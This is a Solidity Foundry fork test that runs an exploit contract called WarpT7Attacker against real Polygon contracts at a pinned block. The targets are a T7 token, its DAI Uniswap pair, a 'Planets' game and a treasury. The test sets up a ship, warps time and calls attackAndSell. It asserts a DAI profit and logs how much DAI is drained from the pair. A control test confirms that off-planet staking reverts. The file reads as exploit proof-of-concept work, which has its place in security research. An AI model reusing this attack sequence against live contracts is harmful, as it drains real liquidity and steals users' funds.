// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
import {WarpT7Attacker, IERC20, IUniswapV2Pair, IPlanets, IStaking} from "../src/WarpT7Attacker.sol";

interface Vm {
    function createSelectFork(string calldata urlOrAlias, uint256 blockNumber) external returns (uint256);
    function envOr(string calldata name, string calldata defaultValue) external view returns (string memory);
    function store(address, bytes32, bytes32) external;
    function warp(uint256) external;
}
interface IT7Treasury { function excessReserves() external view returns (uint256); }

contract WarpT7ForkTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    uint256 constant PIN = 99_980_754;
    IERC20 constant DAI = IERC20(0x8f3Cf7ad23Cd3CaDbD9735AFf958023239c6A063);
    IERC20 constant T7 = IERC20(0x74f2FdE099061460ead6C04a6b374Cb739d2141e);
    IUniswapV2Pair constant PAIR = IUniswapV2Pair(0x33CE2f3762705CEB9f7d2489a42819F74695A6c1);
    IPlanets constant PLANETS = IPlanets(0x11066d990140083CD74d1F2B67ca7dfDae28aedB);
    IT7Treasury constant TREASURY = IT7Treasury(0x278a9818A31A3ED59005D45ab6b635De46474C0E);
    uint256 constant ATTACK_X = 16_880_000_000;
    event log_named_uint(string key, uint256 val);

    function setUp() public {
        vm.createSelectFork(vm.envOr("RPC_URL_POLYGON", "https://polygon.drpc.org"), PIN);
    }

    function test_Exploit_T7_Rebase() public {
        uint256 gDeploy0 = gasleft();
        WarpT7Attacker atk = new WarpT7Attacker();
        uint256 gDeploy = gDeploy0 - gasleft();
        vm.store(address(DAI), keccak256(abi.encode(address(atk), uint256(0))), bytes32(uint256(1e18)));
        uint256 daiStart = DAI.balanceOf(address(atk));
        (uint112 t7Before, uint112 daiBefore, ) = PAIR.getReserves();
        emit log_named_uint("pairT7Before", uint256(t7Before));
        emit log_named_uint("pairDaiBefore", uint256(daiBefore));
        emit log_named_uint("t7SupplyBefore", T7.totalSupply());
        emit log_named_uint("excessReservesBefore", TREASURY.excessReserves());
        uint256 gSetup0 = gasleft();
        atk.setupShip();
        uint256 gSetup = gSetup0 - gasleft();
        emit log_named_uint("deployGas", gDeploy);
        emit log_named_uint("setupGas", gSetup);
        (uint256 arrival, uint256 planetId, ) = PLANETS.getDockedInfo(28);
        emit log_named_uint("partsBought", atk.partsBought());
        emit log_named_uint("fuelAdded", atk.fuelAdded());
        emit log_named_uint("travelWaitSec", arrival - block.timestamp);
        require(planetId == 2, "not planet 2");
        vm.warp(arrival + 1);
        uint256 gAttack0 = gasleft();
        atk.attackAndSell(ATTACK_X);
        uint256 gAttack = gAttack0 - gasleft();
        emit log_named_uint("attackAndSellGas", gAttack);
        uint256 daiEnd = DAI.balanceOf(address(this));
        emit log_named_uint("daiProfit_vs_1e18", daiEnd - 1e18);
        (, uint112 daiAfter, ) = PAIR.getReserves();
        emit log_named_uint("pairDaiDrained", uint256(daiBefore) - uint256(daiAfter));
        emit log_named_uint("t7SupplyAfter", T7.totalSupply());
        emit log_named_uint("excessReservesAfter", TREASURY.excessReserves());
        require(daiEnd > 1e18 + 6_800_000_000_000_000, "profit < 6.8 DAI");
        require(T7.totalSupply() == 660812705123, "supply");
    }

    function test_Control_NoPlanetStakeReverts() public {
        WarpT7Attacker atk = new WarpT7Attacker();
        vm.store(address(T7), keccak256(abi.encode(address(atk), uint256(0))), bytes32(uint256(1e9)));
        bool ok = false;
        try IStaking(0x196c3DdE34a9A692F06387E39381feDeD86d123a).stake(1e9, address(atk)) { ok = true; } catch {}
        emit log_named_uint("off_planet_stake_succeeded", ok ? 1 : 0);
        require(!ok, "off-planet stake must revert");
        require(T7.balanceOf(0x196c3DdE34a9A692F06387E39381feDeD86d123a) == 2526365882, "pool C unchanged");
    }
}
